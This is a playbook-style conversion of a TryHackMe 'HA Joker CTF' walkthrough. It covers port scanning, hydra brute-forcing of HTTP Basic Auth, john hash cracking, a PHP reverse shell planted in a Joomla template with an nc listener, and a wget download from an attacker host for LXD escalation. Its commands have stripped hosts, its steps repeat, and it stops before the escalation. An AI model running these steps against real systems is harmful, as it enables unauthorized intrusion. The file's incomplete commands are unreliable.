---
id: challenge-ha-joker-ctf-5e5129
name: HA Joker CTF
description: "Batman hits Joker."* A guided walkthrough room themed around the Dark Knight — not a classic user.txt / root.txt boot-to-root, but a 19-question path through enumeration, credential cracking, Joomla exploitation, and container-based privilege escalation. Objectives: Enumerate Apache services on two HTTP ports Gain a shell as www-data via Joomla Escalate to root through LXD group membership Complete all guided questions on TryHackMe
category: web
triggers: [ha joker ctf, general, tryhackme, joker, ctf]
tools: [nmap, gobuster, dirb, nikto, wget, netcat, python, file, john, hydra, git]
artifacts: [.txt, .zip, .gz]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: elyasuuuuu-write-up-1eda09b56345
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HA Joker CTF

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `elyasuuuuu-write-up-1eda09b56345.json` (`TECH-EFF0B57AFC4D673F`)
**Source validation:** `imported`

## When to use

- HA Joker CTF
- general
- TryHackMe

## Steps

### 1. Reconnaissance

Deploy the machine, note the IP, and run a full port scan:

```bash
sudo nmap -p- -sV -sC -T4
```

### 2. Port 80 — Unauthenticated Web

Browse http:/// — a Joker-themed landing page. Directory enumeration: secret.txt excerpt:

```bash
gobuster dir -u http:/// -w /usr/share/wordlists/dirb/common.txt -x txt,php,html
```

### 3. Port 80 — Unauthenticated Web (command 2)

Browse http:/// — a Joker-themed landing page. Directory enumeration: secret.txt excerpt: Documented artifact: Batman hits Joker. Joker: "Bats you may be a rock but you won't break me." (Laughs!) Batman: "I will break you with this rock. You made a mistake now." Joker: "This is one of your 100 poor jokes, when will you get a sense of humor bats! You are dumb as a rock." Joker: "HA! HA! HA! HA! HA! HA! HA! HA! HA! HA! HA! HA!"

### 4. Port 8080 — Basic Auth & Joomla CMS

Port 8080 requires HTTP Basic Authentication. The theme points to username joker: After login, the site is a Joomla CMS blog. Authenticated Nikto scan: Key findings: /administrator/ — Joomla admin panel /backup.zip — password-protected backup archive /robots.txt — lists sensitive directories

```bash
hydra -l joker -P /usr/share/wordlists/rockyou.txt  -s 8080 http-get
```

### 5. Port 8080 — Basic Auth & Joomla CMS (command 2)

Port 8080 requires HTTP Basic Authentication. The theme points to username joker: After login, the site is a Joomla CMS blog. Authenticated Nikto scan: Key findings: /administrator/ — Joomla admin panel /backup.zip — password-protected backup archive /robots.txt — lists sensitive directories

```bash
nikto -host http://:8080/ -id joker:
```

### 6. Backup Extraction & Database Dump

Download backup.zip, extract the hash, and crack with John: The ZIP password matches the Basic Auth password — worth noting for later questions. Inside: db/joomladb.sql — full Joomla database dump. Search the SQL dump for the superuser entry and crack the bcrypt hash: Use the recovered credentials to log into http://:8080/administrator/.

```bash
zip2john backup.zip > hash.txt
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
unzip backup.zip
```

### 7. Backup Extraction & Database Dump (command 2)

Download backup.zip, extract the hash, and crack with John: The ZIP password matches the Basic Auth password — worth noting for later questions. Inside: db/joomladb.sql — full Joomla database dump. Search the SQL dump for the superuser entry and crack the bcrypt hash: Use the recovered credentials to log into http://:8080/administrator/.

```bash
john hash_joomla --wordlist=/usr/share/wordlists/rockyou.txt
```

### 8. Initial Access — Reverse Shell

1. Navigate to Extensions → Templates → Site Templates 2. Select an active template (protostar or beez3) 3. Create or edit a PHP file with a reverse shell payload 4. Start a listener: 5. Trigger the shell via the template URL: Stabilize the shell: The www-data user belongs to the lxd group — the privilege escalation vector.

```bash
nc -lvnp 4444
```

### 9. Initial Access — Reverse Shell (command 2)

1. Navigate to Extensions → Templates → Site Templates 2. Select an active template (protostar or beez3) 3. Create or edit a PHP file with a reverse shell payload 4. Start a listener: 5. Trigger the shell via the template URL: Stabilize the shell: The www-data user belongs to the lxd group — the privilege escalation vector. Documented artifact: http://:8080/templates/protostar/shell.php

### 10. Initial Access — Reverse Shell (command 3)

1. Navigate to Extensions → Templates → Site Templates 2. Select an active template (protostar or beez3) 3. Create or edit a PHP file with a reverse shell payload 4. Start a listener: 5. Trigger the shell via the template URL: Stabilize the shell: The www-data user belongs to the lxd group — the privilege escalation vector.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# CTRL+Z → stty raw -echo; fg
export TERM=xterm
id
# uid=33(www-data) gid=33(www-data) groups=33(www-data),115(lxd)
```

### 11. Transfer image to target

On attack machine: On target (/tmp):

```bash
python3 -m http.server 8000
```

### 12. Transfer image to target (command 2)

On attack machine: On target (/tmp):

```bash
wget http://:8000/alpine-v3.13-x86_64-*.tar.gz
```

## Placeholders to review

`CTRL`, `TERM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
